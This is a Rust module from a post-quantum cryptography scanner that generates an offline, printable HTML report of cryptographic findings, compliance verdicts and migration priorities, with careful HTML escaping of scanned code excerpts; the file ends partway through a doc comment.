//! Standalone interactive HTML report, styled for both screen and PDF printing.
//!
//! The format an auditor forwards. SARIF goes into a pipeline and the JSON into
//! a script; this one is read by a person who was not at the terminal, explored
//! interactively in a browser without any server, and printed to PDF for a file
//! that outlives the scan (ADR-046).
//!
//! # Escaping is the security surface of this module
//!
//! Every other reporter emits data. This one emits a document a browser
//! executes. A finding carries an excerpt of the scanned source, which is
//! attacker-supplied the moment somebody scans a repository they did not
//! write: a file containing `<script>` would put that script inside a report
//! an auditor opens. Everything interpolated here goes through [`escape`],
//! including the values this project produces itself - a value that is safe
//! today stops being safe the day its provenance changes, and remembering
//! which is which is exactly the reasoning that fails.
//!
//! The interactive script in [`crate::html_assets::SCRIPT`] is a compile-time
//! static string with zero interpolated data. All per-finding metadata lives in
//! strictly escaped `data-*` HTML attributes, and the script never assigns to
//! `innerHTML`.
//!
//! # Three constraints the styling answers to
//!
//! **No network.** No font service, no stylesheet host, no CDN, no external
//! script. A strict Content-Security-Policy (`default-src 'none'`) enforces
//! this in the browser.
//!
//! **Printable.** The screen rendering is dark, per the design system. Printed,
//! a dark background is unreadable and empties a cartridge, so `@media print`
//! inverts to ink on white, hides interactive controls, repeats table headers,
//! and expands finding details for an audit-ready PDF.
//!
//! **Never colour alone.** WCAG 2.1 AA, criterion 1.4.1: the verdict, priority,
//! and severity are written next to the colour that carries them, so a report
//! read in greyscale or by a colour-blind reader loses nothing.
//!
//! # No timestamp
//!
//! Two scans of an unchanged tree produce byte-identical documents, and a test
//! in `pqc-scan` enforces it. A generation date would break that for a line
//! nobody needs: the report describes a state of the filesystem, not a moment.

use crate::html_assets::{CSP, SCRIPT, STYLE};
use crate::report::{context_line, declaration_only_count, declaration_only_line, priority_counts};
use pqc_core::algorithm::{AlgorithmRegistry as _, Primitive, QuantumRisk};
use pqc_core::baseline::{BaselineDiff, BaselineStatus};
use pqc_core::compliance::{Assessment, Verdict};
use pqc_core::context::{ContextReport, Priority, MOSCA_FORMULA, PRIORITY_MATRIX};
use pqc_core::coverage::Coverage;
use pqc_core::error::CoreError;
use pqc_core::finding::{Finding, Severity};
use pqc_core::report::{ReportFormat, ReportGenerator, ReportInput};
use pqc_core::summary::Summary;
use pqc_rules::StaticRegistry;
use std::fmt::Write as _;

const TOOL_NAME: &str = "pqc-scan";

/// Standalone interactive HTML output.
pub(crate) struct HtmlReport;

impl ReportGenerator for HtmlReport {
    fn format(&self) -> ReportFormat {
        ReportFormat::Html
    }

    fn render(&self, input: &ReportInput<'_>) -> Result<String, CoreError> {
        let registry = StaticRegistry::new();
        let mut out = String::new();

        // write! to a String cannot fail; the Result is discarded rather than
        // unwrapped, which the workspace lints forbid.
        let _ = writeln!(
            out,
            "<!DOCTYPE html>\n<html lang=\"en\">\n<head>\n\
             <meta charset=\"utf-8\">\n\
             <meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">\n\
             <meta http-equiv=\"Content-Security-Policy\" content=\"{CSP}\">\n\
             <title>{TOOL_NAME} report</title>\n<style>\n{STYLE}\n</style>\n\
             </head>\n<body>"
        );

        write_header(&mut out, input);

        let summary = Summary::of(input.findings, input.assessment);
        write_headline(&mut out, &summary, input);
        write_coverage(&mut out, input.coverage);
        write_components(&mut out, input.components);
        write_severity_counts(&mut out, input.findings);
        write_compliance_counts(
            &mut out,
            input.assessment,
            input.context,
            input.findings,
            input,
        );
        if let Some(diff) = input.progress.and_then(|p| p.baseline.as_ref()) {
            write_progress(&mut out, diff);
        }
        write_migration_plan(&mut out, &summary);
        write_findings(&mut out, input, &registry);

        let _ = writeln!(
            out,
            "<footer>Generated offline. This report contains the scanned \
             project's own code; treat it as you would that code. \
             Run with <span class=\"mono\">--anonymize</span> to strip paths \
             and excerpts before sharing.</footer>\n\
             <script>\n{SCRIPT}\n</script>\n</body>\n</html>"
        );

        Ok(out)
    }
}

fn write_header(out: &mut String, input: &ReportInput<'_>) {
    let as_of = input
        .assessment
        .and_then(Assessment::as_of)
        .map(|d| {
            format!(
                " &middot; as-of <span class=\"mono\">{}</span>",
                escape(&d.to_string())
            )
        })
        .unwrap_or_default();

    let _ = writeln!(
        out,
        "<header class=\"report-header\">\n<div>\n\
         <h1>Cryptographic inventory</h1>\n\
         <p class=\"provenance\">{} {} &middot; profile <span class=\"mono\">{}</span>{}\
         &middot; root <span class=\"mono\">{}</span></p>\n\
         </div>\n\
         <button type=\"button\" id=\"pqc-print-btn\" class=\"btn btn-print no-print\">Imprimer / PDF</button>\n\
         </header>",
        escape(TOOL_NAME),
        escape(env!("CARGO_PKG_VERSION")),
        escape(&input.profile.to_string()),
        as_of,
        escape(input.scanned_root),
    );
}

/// Executive KPI cards.
///
/// Deliberately not a single score. The count of files is the unit of work, the
/// count of findings the unit of observation, and the share of non-compliant
/// findings is written over its denominator because the denominator is what
/// makes it mean anything: it rises when compliant code is added and does not
/// move when a system is migrated.
fn write_headline(out: &mut String, summary: &Summary, input: &ReportInput<'_>) {
    let findings = input.findings.len();
    let _ = writeln!(out, "<h2>At a glance</h2>\n<ul class=\"headline\">");
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{}</span> \
         <span class=\"label\">files affected</span>\
         <span class=\"note\">the unit of migration work</span></li>",
        summary.files_touched()
    );
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{findings}</span> \
         <span class=\"label\">findings</span>\
         <span class=\"note\">locations across those files</span></li>"
    );

    if summary.has_evaluation() {
        let bad = summary.non_compliant();
        let class = if bad > 0 {
            "non-compliant"
        } else {
            "compliant"
        };
        let _ = writeln!(
            out,
            "<li class=\"{class}\"><span class=\"value\">{bad} / {}</span> \
             <span class=\"label\">non-compliant</span>\
             <span class=\"note\">of the findings evaluated</span></li>",
            summary.evaluated()
        );
    } else {
        let _ = writeln!(
            out,
            "<li><span class=\"value\">&mdash;</span> \
             <span class=\"label\">non-compliant</span>\
             <span class=\"note\">no profile was applied</span></li>"
        );
    }

    if !input.components.is_empty() {
        let _ = writeln!(
            out,
            "<li><span class=\"value\">{}</span> \
             <span class=\"label\">cryptographic libraries</span>\
             <span class=\"note\">named by dependency files</span></li>",
            input.components.len()
        );
    }

    if let Some(context) = input.context {
        if let Some(horizon) = &context.horizon {
            let mut evaluated = 0usize;
            let mut exposed = 0usize;
            for finding in input.findings {
                if let Some(mosca) = context.mosca(&finding.id) {
                    evaluated += 1;
                    if mosca.exposed() {
                        exposed += 1;
                    }
                }
            }
            let class = if exposed > 0 { "p1" } else { "compliant" };
            let _ = writeln!(
                out,
                "<li class=\"{class}\"><span class=\"value\">{exposed} / {evaluated}</span> \
                 <span class=\"label\">Mosca-exposed</span>\
                 <span class=\"note\">x + y &gt; z (z = {}y)</span></li>",
                horizon.years
            );
        }
    }

    let _ = writeln!(out, "</ul>");
}

/// Files the tool opened, against files it had no parser for.
///
/// Always present. An empty table of findings on an unmeasured tree looks
/// identical to a clean scan of a measured one; printing the gap is what tells
/// them apart.
fn write_coverage(out: &mut String, coverage: Option<&Coverage>) {
    let _ = writeln!(out, "<h2>What was analysed</h2>");
    let Some(coverage) = coverage else {
        let _ = writeln!(
            out,
            "<p class=\"empty\">Coverage was not measured for this run, so this report \
             cannot say what the scan did not open.</p>"
        );
        return;
    };
    if coverage.saw_nothing() {
        let _ = writeln!(
            out,
            "<p class=\"empty\">The walk found no file at all under the scanned root.</p>"
        );
        return;
    }

    let _ = writeln!(out, "<ul class=\"counts\">");
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{}</span> <span class=\"label\">files opened</span></li>",
        coverage.claimed()
    );
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{}</span> \
         <span class=\"label\">not analysed</span></li>",
        coverage.unclaimed()
    );
    if coverage.oversize() > 0 {
        let _ = writeln!(
            out,
            "<li class=\"undetermined\"><span class=\"value\">{}</span> \
             <span class=\"label\">over the {} MiB limit</span></li>",
            coverage.oversize(),
            pqc_scan::MAX_FILE_BYTES / (1024 * 1024)
        );
    }
    if coverage.unreadable() > 0 {
        let _ = writeln!(
            out,
            "<li class=\"undetermined\"><span class=\"value\">{}</span> \
             <span class=\"label\">unreadable</span></li>",
            coverage.unreadable()
        );
    }
    let _ = writeln!(out, "</ul>");

    let rows = coverage.by_extension();
    if rows.is_empty() {
        let _ = writeln!(
            out,
            "<p class=\"empty\">Every file under the root carries an extension this build \
             can open. That is not a guarantee that every one of them was parsed.</p>"
        );
        return;
    }

    let _ = writeln!(
        out,
        "<p>No detector in this build claims the following extensions. Files carrying \
         them were never opened, so nothing was found in them and nothing could be.</p>\n\
         <table>\n<thead><tr><th>Extension</th><th>Files not analysed</th></tr></thead>\n\
         <tbody>"
    );
    for (extension, count) in rows.into_iter().take(10) {
        let _ = writeln!(
            out,
            "<tr><td class=\"mono\">{}</td><td>{count}</td></tr>",
            escape(extension)
        );
    }
    let _ = writeln!(out, "</tbody>\n</table>");
}

/// Primitives that carry a migration target, ordered by how often they appear.
///
/// The sizing of the work: "12 RSA, 8 ECDSA" is what a migration plan is costed
/// from, where a total of forty-five findings is not.
///
/// One hue for every bar. The primitive is named in its own row, so colour
/// carries no identity here, and a second hue would be read as a status next to
/// the severity and verdict badges - which is the one thing it must not mean.
///
/// Every bar is labelled with its count, so the chart needs no axis and no
/// hover layer: there is nothing a tooltip would add that the row does not
/// already state. That is what lets the section stay script-free.
fn write_migration_plan(out: &mut String, summary: &Summary) {
    let _ = writeln!(out, "<h2>Primitives to replace</h2>");
    let rows = summary.to_replace();
    let Some(largest) = rows.first().map(|row| row.1) else {
        let _ = writeln!(
            out,
            "<p class=\"empty\">No finding carries a migration target. Either nothing \
             was found, or the primitives observed have no replacement in the rule \
             base yet.</p>"
        );
        return;
    };

    let _ = writeln!(out, "<div class=\"plan\">");
    for (algorithm, count) in rows {
        // Integer arithmetic on two counts this program produced. `largest` is
        // non-zero because it comes from a row that exists, and the ratio is
        // capped at 100 by construction.
        let width = count.saturating_mul(100) / largest;
        let _ = writeln!(
            out,
            "<span class=\"name mono\">{}</span>\
             <span class=\"track\"><span class=\"bar\" style=\"width:{width}%\"></span></span>\
             <span class=\"count\">{count}</span>",
            escape(algorithm.as_str())
        );
    }
    let _ = writeln!(out, "</div>");
}

fn write_severity_counts(out: &mut String, findings: &[Finding]) {
    let _ = writeln!(out, "<h2>Findings by severity</h2>\n<ul class=\"counts\">");
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{}</span> <span class=\"label\">total</span></li>",
        findings.len()
    );
    for severity in Severity::ALL {
        let count = findings
            .iter()
            .filter(|finding| finding.severity == severity)
            .count();
        let _ = writeln!(
            out,
            "<li class=\"{0}\"><span class=\"value\">{count}</span> \
             <span class=\"label\">{0}</span></li>",
            escape(severity.as_str())
        );
    }
    let _ = writeln!(out, "</ul>");
}

/// Baseline counts and the series over time (ADR-033).
fn write_progress(out: &mut String, diff: &BaselineDiff) {
    let _ = writeln!(out, "<h2>Progress</h2>");
    let _ = writeln!(
        out,
        "<p class=\"label\">Baseline {}: {} new, {} unchanged, {} fixed</p>",
        escape(&diff.file),
        diff.count(BaselineStatus::New),
        diff.count(BaselineStatus::Unchanged),
        diff.fixed.len()
    );
    let _ = writeln!(
        out,
        "<table><thead><tr><th>As of</th><th>Findings</th><th>Non-compliant</th></tr></thead><tbody>"
    );
    for entry in &diff.history {
        let _ = writeln!(
            out,
            "<tr><td>{}</td><td>{}</td><td>{}</td></tr>",
            escape(entry.as_of.as_deref().unwrap_or("?")),
            entry.findings,
            entry.non_compliant
        );
    }
    let _ = writeln!(out, "</tbody></table>");
}

/// Verdict counts, context & priority summary, or a sentence saying no profile
/// could be applied.
///
/// A silent section would read as "nothing to report", which is the one thing
/// it must not say.
fn write_compliance_counts(
    out: &mut String,
    assessment: Option<&Assessment>,
    context: Option<&ContextReport>,
    findings: &[Finding],
    input: &ReportInput<'_>,
) {
    let _ = writeln!(out, "<h2>Compliance</h2>");
    if let Some(assessment) = assessment {
        let declared = declaration_only_count(input, assessment);
        if declared > 0 {
            let _ = writeln!(
                out,
                "<p class=\"label\">{}</p>",
                escape(&declaration_only_line(declared, input.strict_declarations))
            );
        }
    }
    let Some(assessment) = assessment else {
        let _ = writeln!(
            out,
            "<p class=\"empty\">No compliance profile was evaluated for this run.</p>"
        );
        return;
    };
    if let Some(as_of) = assessment.as_of() {
        let _ = writeln!(
            out,
            "<p class=\"label\">{} evaluated as of {}</p>",
            escape(&assessment.profile().to_string()),
            escape(&as_of.to_string())
        );
    }
    if let Some(context) = context {
        let horizon = context.horizon.as_ref().map_or_else(
            || "no CRQC horizon set: no Mosca result".to_owned(),
            |h| format!("CRQC horizon z = {} years, source: {}", h.years, h.source),
        );
        let pcounts = priority_counts(context, findings);
        let counts_text: Vec<String> = pcounts
            .iter()
            .map(|(name, count)| format!("{count} {name}"))
            .collect();
        let _ = writeln!(
            out,
            "<p class=\"label\">Declared context: {} ({}); priorities: {}</p>\n<p class=\"label\">{}</p>",
            escape(&context.file),
            escape(&horizon),
            escape(&counts_text.join(", ")),
            escape(MOSCA_FORMULA)
        );
        let _ = writeln!(out, "<p class=\"label\">{}</p>", escape(PRIORITY_MATRIX));

        let _ = writeln!(out, "<ul class=\"counts priority-counts\">");
        for (name, count) in &pcounts {
            let class = name.to_ascii_lowercase();
            let _ = writeln!(
                out,
                "<li class=\"{}\"><span class=\"value\">{count}</span> \
                 <span class=\"label\">{}</span></li>",
                escape(&class),
                escape(name)
            );
        }
        let _ = writeln!(out, "</ul>");
    }
    let _ = writeln!(out, "<ul class=\"counts\">");
    for verdict in Verdict::ALL {
        let _ = writeln!(
            out,
            "<li class=\"{0}\"><span class=\"value\">{1}</span> \
             <span class=\"label\">{0}</span></li>",
            escape(verdict.as_str()),
            assessment.count(verdict)
        );
    }
    let _ = writeln!(out, "</ul>");
}

fn primitive_label(primitive: Primitive) -> &'static str {
    match primitive {
        Primitive::KeyExchange => "key-exchange",
        Primitive::Signature => "signature",
        Primitive::Encryption => "encryption",
        Primitive::Hash => "hash",
        Primitive::Symmetric => "symmetric",
        Primitive::Protocol => "protocol",
        _ => "other",
    }
}

fn quantum_risk_label(risk: QuantumRisk) -> &'static str {
    match risk {
        QuantumRisk::Broken => "broken",
        QuantumRisk::Weakened => "weakened",
        QuantumRisk::Resistant => "resistant",
        QuantumRisk::NotApplicable => "not-applicable",
        _ => "unknown",
    }
}

fn verdict_rank(verdict: Option<Verdict>) -> u8 {
    match verdict {
        Some(Verdict::NonCompliant) => 0,
        Some(Verdict::Undetermined) => 1,
        Some(Verdict::RecommendationNotMet) => 2,
        Some(Verdict::Transitional) => 3,
        Some(Verdict::NotApplicable) => 4,
        Some(Verdict::Compliant) => 5,
        _ => 6,
    }
}

fn priority_rank(priority: Option<Priority>) -> u8 {
    match priority {
        Some(Priority::P1) => 1,
        Some(Priority::P2) => 2,
        Some(Priority::P3) => 3,
        Some(Priority::P4) => 4,
        None => 5,
    }
}

fn write_findings_toolbar(out: &mut String, input: &ReportInput<'_>) {
    let total = input.findings.len();
    let has_context = input.context.is_some();

    let _ = writeln!(
        out,
        "<div class=\"toolbar no-print\" id=\"pqc-toolbar\" role=\"region\" aria-label=\"Filter findings\">\n\
         <input type=\"search\" id=\"pqc-search\" placeholder=\"Search path, algorithm, citation, rationale...\" aria-label=\"Search findings\">\n\
         <select id=\"pqc-filter-verdict\" aria-label=\"Filter by verdict\">\n\
         <option value=\"\">All verdicts</option>"
    );
    for verdict in Verdict::ALL {
        let _ = writeln!(
            out,
            "<option value=\"{0}\">{0}</option>",
            escape(verdict.as_str())
        );
    }
    if input.assessment.is_none() {
        let _ = writeln!(
            out,
            "<option value=\"not-evaluated\">not-evaluated</option>"
        );
    }
    let _ = writeln!(out, "</select>");

    if has_context {
        let _ = writeln!(
            out,
            "<select id=\"pqc-filter-priority\" aria-label=\"Filter by priority\">\n\
             <option value=\"\">All priorities</option>\n\
             <option value=\"P1\">P1</option>\n\
             <option value=\"P2\">P2</option>\n\
             <option value=\"P3\">P3</option>\n\
             <option value=\"P4\">P4</option>\n\
             <option value=\"none\">no priority</option>\n\
             </select>"
        );
    }

    let _ = writeln!(
        out,
        "<select id=\"pqc-filter-severity\" aria-label=\"Filter by severity\">\n\
         <option value=\"\">All severities</option>"
    );
    for severity in Severity::ALL {
        let _ = writeln!(
            out,
            "<option value=\"{0}\">{0}</option>",
            escape(severity.as_str())
        );
    }
    let _ = writeln!(out, "</select>");

    let _ = writeln!(
        out,
        "<select id=\"pqc-filter-quantum\" aria-label=\"Filter by quantum threat\">\n\
         <option value=\"\">All quantum threats</option>\n\
         <option value=\"broken\">broken (Shor)</option>\n\
         <option value=\"weakened\">weakened (Grover)</option>\n\
         <option value=\"resistant\">resistant</option>\n\
         <option value=\"not-applicable\">not-applicable</option>\n\
         </select>"
    );

    let _ = writeln!(
        out,
        "<select id=\"pqc-filter-category\" aria-label=\"Filter by category\">\n\
         <option value=\"\">All categories</option>\n\
         <option value=\"key-exchange\">key-exchange</option>\n\
         <option value=\"signature\">signature</option>\n\
         <option value=\"encryption\">encryption</option>\n\
         <option value=\"hash\">hash</option>\n\
         <option value=\"symmetric\">symmetric</option>\n\
         <option value=\"protocol\">protocol</option>\n\
         </select>"
    );

    let _ = writeln!(
        out,
        "<span id=\"pqc-count\" class=\"count-badge\">{total} / {total} findings</span>\n\
         <button type=\"button\" id=\"pqc-toggle-details\" class=\"btn\">Expand all</button>\n\
         <button type=\"button\" id=\"pqc-reset\" class=\"btn\">Reset filters</button>\n\
         </div>"
    );

    // Quick filter chips for verdicts and priorities.
    let _ = writeln!(out, "<div class=\"chips no-print\" id=\"pqc-chips\">");
    if let Some(assessment) = input.assessment {
        for verdict in Verdict::ALL {
            let count = assessment.count(verdict);
            if count > 0 {
                let _ = writeln!(
                    out,
                    "<button type=\"button\" class=\"chip {0}\" data-chip-kind=\"verdict\" \
                     data-chip-value=\"{0}\" aria-pressed=\"false\">{0} ({count})</button>",
                    escape(verdict.as_str())
                );
            }
        }
    }
    if let Some(context) = input.context {
        for (name, count) in priority_counts(context, input.findings) {
            if count > 0 {
                let class = name.to_ascii_lowercase();
                let _ = writeln!(
                    out,
                    "<button type=\"button\" class=\"chip {0}\" data-chip-kind=\"priority\" \
                     data-chip-value=\"{1}\" aria-pressed=\"false\">{1} ({count})</button>",
                    escape(&class),
                    escape(name)
                );
            }
        }
    }
    let _ = writeln!(out, "</div>");
}

fn write_findings(out: &mut String, input: &ReportInput<'_>, registry: &StaticRegistry) {
    let _ = writeln!(out, "<h2>Findings</h2>");
    if input.findings.is_empty() {
        let _ = writeln!(
            out,
            "<p class=\"empty\">No cryptographic material was found in the scanned tree. \
             That is not a clean bill of health: see the known limits of the tool.</p>"
        );
        return;
    }

    write_findings_toolbar(out, input);

    let has_context = input.context.is_some();
    let _ = write!(
        out,
        "<table id=\"pqc-findings-table\">\n<thead><tr>\
         <th class=\"sortable\" data-sort=\"location\" tabindex=\"0\" role=\"button\" aria-sort=\"none\">Location</th>\
         <th class=\"sortable\" data-sort=\"algorithm\" tabindex=\"0\" role=\"button\" aria-sort=\"none\">Primitive</th>\
         <th class=\"sortable\" data-sort=\"category\" tabindex=\"0\" role=\"button\" aria-sort=\"none\">Category</th>\
         <th class=\"sortable\" data-sort=\"severity\" tabindex=\"0\" role=\"button\" aria-sort=\"none\">Severity</th>\
         <th class=\"sortable\" data-sort=\"verdict\" tabindex=\"0\" role=\"button\" aria-sort=\"none\">Verdict</th>"
    );
    if has_context {
        let _ = write!(
            out,
            "<th class=\"sortable\" data-sort=\"priority\" tabindex=\"0\" role=\"button\" aria-sort=\"none\">Priority</th>"
        );
    }
    let _ = writeln!(
        out,
        "<th class=\"sortable\" data-sort=\"remediation\" tabindex=\"0\" role=\"button\" aria-sort=\"none\">Remediation</th>\
         </tr></thead>\n<tbody>"
    );

    for finding in input.findings {
        write_finding_row(out, finding, input, registry, has_context);
    }

    let _ = writeln!(
        out,
        "</tbody>\n</table>\n\
         <p id=\"pqc-no-matches\" class=\"no-matches\">No findings match the current filters.</p>"
    );
}

fn write_finding_row(
    out: &mut String,
    finding: &Finding,
    input: &ReportInput<'_>,
    registry: &StaticRegistry,
    has_context: bool,
) {
    let verdict = input
        .assessment
        .and_then(|assessment| assessment.verdict(&finding.id));
    let evaluation = input
        .assessment
        .and_then(|assessment| assessment.evaluation(&finding.id));
    let verdict_str = verdict.map_or("not-evaluated", Verdict::as_str);

    let priority = input
        .context
        .and_then(|context| context.priority(&finding.id));
    let priority_str = priority.map_or("none", Priority::as_str);

    let algo_info = registry
        .get(&finding.algorithm)
        .or_else(|| registry.resolve(finding.algorithm.as_str()));
    let category_str = algo_info.map_or("unknown", |a| primitive_label(a.primitive));
    let quantum_str = algo_info.map_or("unknown", |a| quantum_risk_label(a.risk));

    let location_str = finding.location.to_string();
    let remediation_str = finding
        .remediation
        .as_ref()
        .map_or_else(String::new, |r| r.target.instruction(&finding.algorithm));
    let profile_remediation = evaluation.and_then(|e| e.remediation.as_ref());
    let remediation_sort_str = if !remediation_str.is_empty() {
        remediation_str.as_str()
    } else if let Some(rem) = profile_remediation {
        rem.recommendation.as_str()
    } else {
        ""
    };

    let ctx_line = input
        .context
        .and_then(|context| context_line(finding, context));

    // Build lowercased searchable hay for client-side free-text filtering.
    let mut hay = String::new();
    let _ = write!(
        hay,
        "{} {} {} {} {} {} {}",
        finding.id.as_str(),
        location_str,
        finding.algorithm.as_str(),
        category_str,
        quantum_str,
        verdict_str,
        remediation_str
    );
    if let Some(e) = evaluation {
        let _ = write!(hay, " {} {} {}", e.basis.as_str(), e.rationale, e.reference);
        if let Some(rem) = &e.remediation {
            let _ = write!(
                hay,
                " {} {} {}",
                input.profile, rem.recommendation, rem.reference
            );
        }
    }
    if let Some(line) = &ctx_line {
        let _ = write!(hay, " {line}");
    }
    if let Some(evidence) = &finding.evidence {
        let _ = write!(hay, " {evidence}");
    }

    let _ = writeln!(
        out,
        "<tr data-verdict=\"{}\" data-verdict-rank=\"{}\" \
         data-priority=\"{}\" data-priority-rank=\"{}\" \
         data-severity=\"{}\" data-score=\"{}\" \
         data-quantum=\"{}\" data-category=\"{}\" \
         data-location=\"{}\" data-algorithm=\"{}\" \
         data-remediation=\"{}\" data-search=\"{}\">",
        escape(verdict_str),
        verdict_rank(verdict),
        escape(priority_str),
        priority_rank(priority),
        escape(finding.severity.as_str()),
        finding.score.value(),
        escape(quantum_str),
        escape(category_str),
        escape(&location_str.to_lowercase()),
        escape(&finding.algorithm.as_str().to_lowercase()),
        escape(&remediation_sort_str.to_lowercase()),
        escape(&hay.to_lowercase()),
    );

    // Location column (path + compact inline excerpt preview)
    let _ = write!(out, "<td class=\"location mono\">{}", escape(&location_str));
    if let Some(evidence) = &finding.evidence {
        let _ = write!(out, "<code class=\"evidence\">{}</code>", escape(evidence));
    }
    let _ = writeln!(out, "</td>");

    // Primitive column
    let _ = write!(
        out,
        "<td class=\"mono\">{}",
        escape(finding.algorithm.as_str())
    );
    if finding.strength.is_known() {
        let _ = write!(
            out,
            "<br><span class=\"label\">{}</span>",
            escape(&finding.strength.to_string())
        );
    }
    let _ = writeln!(out, "</td>");

    // Category & quantum threat column
    let _ = writeln!(
        out,
        "<td><span class=\"badge-subtle\">{}</span><br>\
         <span class=\"badge {1}\">{1}</span></td>",
        escape(category_str),
        escape(quantum_str),
    );

    // Severity column
    let _ = writeln!(
        out,
        "<td><span class=\"badge {0}\">{0}</span> {1}</td>",
        escape(finding.severity.as_str()),
        finding.score.value()
    );

    // Verdict + expandable details column
    match verdict {
        Some(v) => {
            let _ = write!(
                out,
                "<td><span class=\"badge {0}\">{0}</span>",
                escape(v.as_str()),
            );
            if let Some(e) = evaluation {
                let _ = write!(
                    out,
                    " <span class=\"badge-subtle\">{}</span>",
                    escape(e.basis.as_str()),
                );
                if let Some(deadline) = e.deadline {
                    let _ = write!(
                        out,
                        "<span class=\"meta-line\">deadline {}</span>",
                        escape(&deadline.to_string())
                    );
                }
            }
            write_finding_details(out, finding, input.profile, evaluation, ctx_line.as_deref());
            let _ = writeln!(out, "</td>");
        }
        None => {
            let _ = write!(out, "<td class=\"empty\">not evaluated");
            if ctx_line.is_some()
                || finding.assumption.is_some()
                || !finding.alternatives.is_empty()
            {
                write_finding_details(out, finding, input.profile, None, ctx_line.as_deref());
            }
            let _ = writeln!(out, "</td>");
        }
    }

    // Optional Priority column when context is loaded
    if has_context {
        match priority {
            Some(p) => {
                let class = p.as_str().to_ascii_lowercase();
                let _ = writeln!(
                    out,
                    "<td><span class=\"badge {0}\">{1}</span></td>",
                    escape(&class),
                    escape(p.as_str())
                );
            }
            None => {
                let _ = writeln!(out, "<td class=\"empty\">&mdash;</td>");
            }
        }
    }

    // Remediation column
    match (&finding.remediation, profile_remediation) {
        (None, None) => {
            let _ = writeln!(out, "<td class=\"empty\">none</td>");
        }
        (finding_rem, profile_rem) => {
            let _ = write!(out, "<td>");
            if let Some(remediation) = finding_rem {
                let _ = write!(out, "{}", escape(&remediation_str));
                if let Some(caveat) = &remediation.caveat {
                    let _ = write!(out, "<br><span class=\"label\">{}</span>", escape(caveat));
                }
            }
            if let Some(remediation) = profile_rem {
                if finding_rem.is_some() {
                    let _ = write!(out, "<br>");
                }
                let _ = write!(
                    out,
                    "<span class=\"label\"><strong>{}:</strong> {}",
                    escape(&input.profile.to_string()),
                    escape(&remediation.recommendation)
                );
                if !remediation.reference.is_empty() {
                    let _ = write!(out, " ({})", escape(&remediation.reference));
                }
                let _ = write!(out, "</span>");
            }
            let _ = writeln!(out, "</td>");
        }
    }

    let _ = writeln!(out, "</tr>");
}

fn write_finding_details(
    out: &mut String,
    finding: &Finding,
    profile: &pqc_core::compliance::ComplianceProfile,
    evaluation: Option<&pqc_core::compliance::Evaluation>,
    ctx_line: Option<&str>,
) {
    let _ = writeln!(
        out,
        "<details class=\"finding-details\"><summary>Details &amp; citation</summary>\
         <div class=\"details-body\"><dl>"
    );
    let _ = writeln!(
        out,
        "<dt>Finding ID</dt><dd class=\"mono\">{}</dd>",
        escape(finding.id.as_str())
    );
    if let Some(e) = evaluation {
        let _ = writeln!(out, "<dt>Basis</dt><dd>{}</dd>", escape(e.basis.as_str()));
        if let Some(deadline) = e.deadline {
            let _ = writeln!(
                out,
                "<dt>Deadline</dt><dd class=\"mono\">{}</dd>",
                escape(&deadline.to_string())
            );
        }
        let _ = writeln!(out, "<dt>Rationale</dt><dd>{}</dd>", escape(&e.rationale));
        let _ = writeln!(out, "<dt>Citation</dt><dd>{}</dd>", escape(&e.reference));
        if let Some(rem) = &e.remediation {
            let _ = writeln!(
                out,
                "<dt>Profile remediation ({})</dt><dd>{}</dd>",
                escape(&profile.to_string()),
                escape(&rem.recommendation)
            );
            if !rem.reference.is_empty() {
                let _ = writeln!(
                    out,
                    "<dt>Remediation source</dt><dd>{}</dd>",
                    escape(&rem.reference)
                );
            }
        }
    }
    if let Some(assumption) = &finding.assumption {
        let _ = writeln!(out, "<dt>Assumption</dt><dd>{}</dd>", escape(assumption));
    }
    if !finding.alternatives.is_empty() {
        let joined: Vec<&str> = finding.alternatives.iter().map(|a| a.as_str()).collect();
        let _ = writeln!(
            out,
            "<dt>Alternatives</dt><dd class=\"mono\">{}</dd>",
            escape(&joined.join(", "))
        );
    }
    if let Some(line) = ctx_line {
        let _ = writeln!(out, "<dt>Context / Mosca</dt><dd>{}</dd>", escape(line));
    }
    if let Some(evidence) = &finding.evidence {
        let _ = writeln!(
            out,
            "<dt>Excerpt</dt><dd><code class=\"evidence\">{}</code></dd>",
            escape(evidence)
        );
    }
    let _ = writeln!(out, "</dl></div></details>");
}

/// Libraries named by dependency files, with their sourced facts (ADR-035).
///
/// Absent when no dependency file named a known library, so a report on a
/// tree without lockfiles does not grow an empty table.
fn write_components(out: &mut String, components: &[pqc_core::component::Component]) {
    if components.is_empty() {
        return;
    }
    let _ = writeln!(
        out,
        "<section class=\"collapsible-section\" id=\"pqc-components\">\n\
         <details open>\n\
         <summary class=\"section-toggle\"><h2>Cryptographic libraries</h2>\
         <span class=\"badge-subtle\">{}</span></summary>\n\
         <p class=\"label\">Named by dependency files (library table {}). \
         A fact says what the library supports, not what this application negotiates.</p>\n\
         <div class=\"lib-toolbar no-print\">\n\
         <input type=\"search\" id=\"pqc-lib-search\" placeholder=\"Filter libraries by name, ecosystem, file...\" aria-label=\"Filter cryptographic libraries\">\n\
         </div>\n\
         <table id=\"pqc-components-table\">\n\
         <thead><tr><th>File</th><th>Library</th><th>Ecosystem</th><th>Category</th><th>Sourced facts</th></tr></thead>\n\
         <tbody>",
        components.len(),
        escape(pqc_rules::libraries::TABLE_VERSION)
    );
    for component in components {
        let mut facts = String::new();
        for (index, fact) in component.readiness.iter().enumerate() {
            let line = crate::components::sentence(component, index).unwrap_or_default();
            let condition = fact
                .condition
                .as_deref()
                .map(|text| format!(" ({})", escape(text)))
                .unwrap_or_default();
            let _ = write!(
                facts,
                "<div>{}{condition} <a href=\"{}\">source</a>, retrieved {}</div>",
                escape(&line),
                escape(&fact.source),
                escape(&fact.retrieved)
            );
        }
        if facts.is_empty() {
            facts.push_str("no sourced entry in the library table");
        }
        let search_key = format!(
            "{} {} {} {}",
            component.location,
            component.label(),
            component.ecosystem,
            component.category
        )
        .to_lowercase();
        let _ = writeln!(
            out,
            "<tr data-search=\"{}\"><td>{}</td><td>{}</td><td>{}</td><td>{}</td><td>{facts}</td></tr>",
            escape(&search_key),
            escape(&component.location.to_string()),
            escape(&component.label()),
            escape(&component.ecosystem),
            escape(&component.category)
        );
    }
    let _ = writeln!(out, "</tbody>\n</table>\n</details>\n</section>");
}

/// HTML text and attribute escaping, applied to everything interpolated into
/// the document.
///
/// The five characters are those that change the meaning of markup. The
